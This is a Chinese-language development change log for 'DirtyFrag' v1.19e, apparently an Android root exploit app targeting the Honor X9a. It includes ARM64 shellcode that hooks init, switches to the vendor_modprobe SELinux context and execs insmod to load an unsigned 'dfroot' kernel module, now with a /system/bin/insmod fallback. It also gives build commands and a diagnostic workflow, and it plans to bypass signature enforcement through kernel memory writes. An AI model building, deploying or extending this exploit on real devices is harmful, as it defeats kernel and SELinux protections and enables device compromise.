# Honor X9a 盲測 v1.19e 修改文檔（App 內建診斷 + insmod fallback）

日期：2026-12-30
版本：`versionCode` 39 / `versionName` 1.19e
相關底稿：
- [`honor-x9a-blind-verification.md`](honor-x9a-blind-verification.md)（原廠核心簽章與 CRC 盲測）
- [`honor-x9a-fix-changes.md`](honor-x9a-fix-changes.md)（5.4.274 symvers / CRC / CI 修復）
- [`honor-x9a-nonroot-log-collection.md`](honor-x9a-nonroot-log-collection.md)（非 root ADB 日誌擷取指南）

## 1. 背景與目的

Honor X9a 5G（`RMO-NX1`，MagicOS 7.1 / Android 13，核心 `5.4.274-qgki-g6bced53b6b8b`）盲測者在**無 root / 無 su** 的情況下安裝 DirtyFrag，執行到 `Triggering hook...` 後 timeout，App 顯示 `EXPLOIT FAILED: CHECK LOGCAT & DMESG`。

先前分析（見 `honor-x9a-blind-verification.md`）確認原廠核心：

```text
CONFIG_MODULE_SIG=y
CONFIG_MODULE_SIG_FORCE=y
CONFIG_MODULE_SIG_ALL=y
CONFIG_MODVERSIONS=y
CONFIG_CFI_CLANG=y
```

且 `.data` 中 `sig_enforce=1`。理論上 `insmod` 載入未簽章的 `dfroot` LKM 時，核心 `module_sig_check()` 會因 `sig_enforce=1` 回 `-EKEYREJECTED`。但盲測現場沒有 root，無法直接 `dmesg` / `su` 讀核心狀態，也無法確認失敗點到底在：

1. 模組簽章強制（`CONFIG_MODULE_SIG_FORCE=y` / `sig_enforce=1`）
2. SELinux 擋住 `debug.dfroot.trigger`、`setexeccon` 或 exec insmod
3. hook 根本沒有在 init 觸發（`/dev/df` 不存在）
4. `/vendor/bin/insmod` 不存在（shellcode 原本寫死該路徑）
5. 盲測者安裝的仍是舊版 v1.19c APK（內嵌錯誤 vermagic 的 9,680 bytes Honor LKM）

本次修改的目的：讓盲測者**不需要 ADB 或 root**，只要在 App 內按「Save log to Downloads」就能取得足以初步判斷的現場資訊，同時補上 `/system/bin/insmod` fallback，避免因 vendor 路徑不存在而完全沒有核心模組載入嘗試。

## 2. 修改檔案總覽

| 檔案 | 狀態 | 修改說明 |
| --- | --- | --- |
| `app/src/main/java/df/root/ExploitRunner.java` | 修改 | 新增 `reportDiagnostics()`、`readFile()`、`describePath()`；原生階段回傳非 0 時輸出 `=== diagnostics ===` |
| `app/src/main/jni/libcxx.S` | 修改 | 新增 `exe_path_alt = "/system/bin/insmod"`；第一個 `execve` 返回後再嘗試 `/system/bin/insmod` |
| `app/build.gradle.kts` | 修改 | `versionCode` 38 → 39、`versionName` `1.19d` → `1.19e` |
| `CHANGELOG.md` | 修改 | 新增 `## 1.19e` 條目 |
| `docs/honor-x9a-nonroot-log-collection.md` | 新增（延續本次工作） | 非 root ADB 完整日誌擷取指南 |
| `docs/honor-x9a-v1.19e-diag-changes.md` | 新增 | 本文檔 |

未修改：`lkm/`、`kernelpatch/`、`app/src/main/jni/ko/*.ko`、`.github/workflows/build.yml`、CI 流程。

## 3. 詳細變更

### 3.1 App 內建診斷：`ExploitRunner.reportDiagnostics()`

`ExploitRunner.run()` 取得 `runBinary(...)` 的 `rc` 後，若 `rc != 0` 就呼叫 `reportDiagnostics(reporter)` 再回傳。診斷輸出全部走既有 `IReporter.report()`，因此：

- 會進 App 畫面與 `logBuffer`
- 會由 `saveLog()` 寫入 device-protected storage 的 `files/last_run.log`
- 會由「Save log to Downloads」寫成 `/sdcard/Download/dirtyfrag_log.txt`
- 會以 tag `dfroot` 進 logcat

實際輸出格式（App log 末尾）：

```text
=== diagnostics ===
diag: sig_enforce = Y
diag: selinux_enforce = 1
diag: tainted = 0
diag: cmdline = ...
diag: build_type = user
diag: debuggable = 0
diag: logd_kernel = ?
diag: hardware = qcom
diag: vbstate = green
diag: trigger = <unset>
diag: /dev/df = missing
diag: /vendor/bin/insmod = present (readable=true, size=...)
diag: /system/bin/insmod = present (readable=true, size=...)
diag: ko_target = present (readable=true, size=...)
```

各欄位來源：

| 欄位 | 來源 | 用途 |
| --- | --- | --- |
| `sig_enforce` | `/sys/module/module/parameters/sig_enforce` | 直接判斷 `CONFIG_MODULE_SIG_FORCE` 是否生效（`Y` / `1` 代表強制簽章） |
| `selinux_enforce` | `/sys/fs/selinux/enforce` | `1` 為 enforcing，`0` 為 permissive |
| `tainted` | `/proc/sys/kernel/tainted` | 若 bit 12（`4096`，unsigned module）被設定，代表核心有載入過未簽章模組（通常僅在 `sig_enforce=0` 時可能） |
| `cmdline` | `/proc/cmdline` | 檢查 `androidboot.*`、`sig_enforce` 等開機參數 |
| `build_type` / `debuggable` | `ro.build.type` / `ro.debuggable` | 是否 user build（影響 `dmesg`、`logd.kernel` 行為） |
| `logd_kernel` | `ro.logd.kernel` | 判斷 `logcat -b kernel` 是否有內容 |
| `hardware` / `vbstate` | `ro.boot.hardware` / `ro.boot.verifiedbootstate` | 機型平台與開機驗證狀態 |
| `trigger` | `debug.dfroot.trigger` | 是否曾成功設定 trigger property（hook 觸發條件之一） |
| `/dev/df` | `File.exists()` | hook shellcode 的一次性 mutex；存在代表 init 的 libbase hook 確實跑過 |
| `/vendor/bin/insmod`、`/system/bin/insmod` | `File.exists()` / `canRead()` / `length()` | 判斷 shellcode 的 exec 目標是否存在 |
| `ko_target` | `/vendor/lib64/libstagefrighthw.so` | 確認 patch 目標庫存在 |

保護設計：

- `readFile()` 以 `FileInputStream` 讀取，例外時回傳 `<ExceptionName: message>` 或 `<ExceptionName>`，不拋出
- `describePath()` 對不存在的路徑回 `missing`
- 診斷區塊只在 `rc != 0` 時輸出，成功路徑不增加 log 長度
- 欄位皆為 system property 或固定路徑讀取，不執行 shell、不增加任何權限需求

### 3.2 原生 shellcode fallback：`libcxx.S`

修改前：

```asm
exe_path:
    .asciz "/vendor/bin/insmod"
...
    // execve("/vendor/bin/insmod", [exe_path, ko_target, NULL], NULL)
    adr     x1, exe_path
    str     x1, [sp]
    adr     x1, ko_target
    str     x1, [sp, 8]
    str     xzr, [sp, 16]
    adr     x0, exe_path
    mov     x1, sp
    mov     x2, xzr
    mov     x8, #SYS_execve
    svc     0
```

修改後在 `.data` 新增 `exe_path_alt`，並在第一個 `execve` 返回後（表示失敗）再嘗試 `/system/bin/insmod`：

```asm
exe_path:
    .asciz "/vendor/bin/insmod"
exe_path_alt:
    .asciz "/system/bin/insmod"
...
    // /vendor/bin/insmod missing or denied: try /system/bin/insmod.
    adr     x1, exe_path_alt
    str     x1, [sp]
    adr     x0, exe_path_alt
    mov     x1, sp
    mov     x2, xzr
    mov     x8, #SYS_execve
    svc     0
```

說明：

- `execve` 成功時不會返回；返回即代表失敗（`ENOENT`、`EACCES` 或被 SELinux 拒絕）
- 第二個 `execve` 沿用同一個 `sp` 上的 argv：`argv[0]` 更新為 `/system/bin/insmod`、`argv[1]` 仍為 `ko_target`、`argv[2]` 為 NULL
- 仍維持 `u:r:vendor_modprobe:s0` SELinux context（第一個 `write(/proc/self/attr/exec)` 不變）；若 vendor domain 無權 exec `/system/bin/insmod`，會在第二次 exec 被 SELinux 拒絕，並由 dmesg 的 `avc: denied` 呈現
- `ko_target` 與 `libcxx_ko_target_off` 在 `.data` 中的相對位移因新增一條字串而改變，但 `exp.c` 執行時以 `libcxx_ko_target_off` 符號動態填入，不需手動改 offset

## 4. 驗證結果

### 4.1 組譯與 shellcode 大小

使用本機 NDK 28.2.13676358 `aarch64-linux-android33-clang` 組譯：

```bash
$NDK/aarch64-linux-android33-clang -I app/src/main/jni -c app/src/main/jni/libcxx.S -o /tmp/frida-work/libcxx.o
```

| 項目 | 修改前（HEAD） | 修改後 |
| --- | --- | --- |
| `libcxx_len` 符號偏移 | `0x1d0`（464 bytes） | `0x1fc`（508 bytes） |
| `libcxx_ko_target_off` 符號偏移 | `0x88` | `0x9c` |
| `.data` 內的 insmod 路徑 | 僅 `/vendor/bin/insmod` | `/vendor/bin/insmod` + `/system/bin/insmod` |

`.data` 內容確認：

```text
0000 2f646576 2f646600 753a723a 76656e64  /dev/df.u:r:vend
0010 6f725f6d 6f647072 6f62653a 7330002f  or_modprobe:s0./
0020 70726f63 2f73656c 662f6174 74722f65  proc/self/attr/e
0030 78656300 2f76656e 646f722f 62696e2f  xec./vendor/bin/
0040 696e736d 6f64002f 73797374 656d2f62  insmod./system/b
0050 696e2f69 6e736d6f 64002f76 656e646f  in/insmod./vendo
```

shellcode 由 464 bytes 增至 508 bytes（+44 bytes，96 bytes 中多出 44），仍遠小於 `libbase.so` / `libc++.so` 尾頁 slack 與 code cave 檢查需求；若實機尾頁 slack 不足，`elf_parser.c` 的 `find_code_cave()` 會自動找 executable segment 內的 zero run，找不到才會回 `DEVICE NOT SUPPORTED`。

### 4.2 App 建置

```bash
export ANDROID_HOME=$HOME/Library/Android/sdk
GRADLE_BIN=$(echo ~/.gradle/wrapper/dists/gradle-9.7.1-bin/*/gradle-9.7.1/bin/gradle)
$GRADLE_BIN :app:assembleDebug
$GRADLE_BIN :app:assembleRelease
```

兩者皆 `BUILD SUCCESSFUL`。

Release APK 檢查（`app/build/outputs/apk/release/dirtyfrag.apk`，783,027 bytes）：

| 檢查 | 結果 |
| --- | --- |
| `aapt2 dump badging` | `package: name='df.root' versionCode='39' versionName='1.19e'` |
| dex 內字串 | 含 `app version: 1.19e`、`=== diagnostics ===`、`diag: sig_enforce = ` |
| `libdfroot.so` | 同時含 `/vendor/bin/insmod` 與 `/system/bin/insmod` |

## 5. 盲測收到 v1.19e log 的判讀流程

盲測者在 v1.19e 失敗後只需按 **Save log to Downloads**，回傳 `dirtyfrag_log.txt`（內含 `=== diagnostics ===`）：

| log 證據 | 判斷 | 下一步 |
| --- | --- | --- |
| `app version: 1.19d` 或更舊 | 不是新 build，Honor LKM 可能仍是舊 vermagic / 舊 shellcode | 先改用 v1.19e |
| `diag: sig_enforce = Y`（或 `1`） | `CONFIG_MODULE_SIG_FORCE=y` 生效 | 仍需要 bugreport dmesg 確認 `Loading of unsigned module is rejected`，並研究核心記憶體寫入或 `mod_verify_sig()` 繞過 |
| `diag: sig_enforce = N`（或 `0`）或檔案不存在 | 簽章強制未生效 | 改查 CRC / vermagic / SELinux / hook 觸發 |
| `diag: selinux_enforce = 1` 且 `trigger = <unset>`、`/dev/df = missing` | hook 未觸發，可能 property 或 exec 被 SELinux 擋 | 需 ADB `bugreport` 查 `avc: denied` |
| `diag: trigger = 1` 且 `/dev/df = missing` | property 有設但 init hook 未跑或 libbase/libc++ hook 未命中 | 需 dmesg / logcat 查 init 載入與 patch 結果 |
| `diag: /dev/df = present (...)` | hook 已執行並嘗試 exec insmod；`/dev/df` 是 mutex | 重開機一次再測；並查 dmesg 是否有簽章拒絕或 AVC denial |
| `diag: /vendor/bin/insmod = missing` 且 `/system/bin/insmod = present` | 舊 shellcode 會 ENOENT；v1.19e 已自動 fallback，需看 dmesg 是否有 `insmod` / 簽章相關紀錄 | 確認使用 v1.19e |
| `diag: ko_target = missing` | patch 目標庫不存在（`detect_ko_target()` 可能選了別的候選） | 需回報實際 `/vendor/lib64` 內容 |

完整 dmesg / AVC 證據仍以 `docs/honor-x9a-nonroot-log-collection.md` 的 `adb bugreport` 流程為準；App log 的診斷區塊是目前無 ADB 時最快的第一手資訊。

## 6. 未解決與限制

1. **`CONFIG_MODULE_SIG_FORCE=y` / `sig_enforce=1` 本身未繞過**：本次修改只增加診斷與 `insmod` fallback，不會讓未簽章 `dfroot` LKM 通過 `mod_verify_sig()`。真正繞過仍需核心記憶體寫入能力（例如其他可利用漏洞把 `sig_enforce` 歸零或 patch `mod_verify_sig()`）。
2. **`/system/bin/insmod` fallback 可能被 SELinux 拒絕**：shellcode 使用的 SELinux context 是 `u:r:vendor_modprobe:s0`，該 domain 是否有權 exec `/system/bin/insmod` 需實機 dmesg 的 `avc: denied` 確認。
3. **尚未實機驗證**：本機無 Honor X9a 實機，僅完成組譯、APK 建置與 APK 內容靜態檢查。
4. **尚未 commit / push**：`CHANGELOG.md`、`app/build.gradle.kts`、`ExploitRunner.java`、`libcxx.S` 與兩份 docs 目前皆為工作區變更；正式發給盲測者前需提交並重新建置 / 發 release APK。
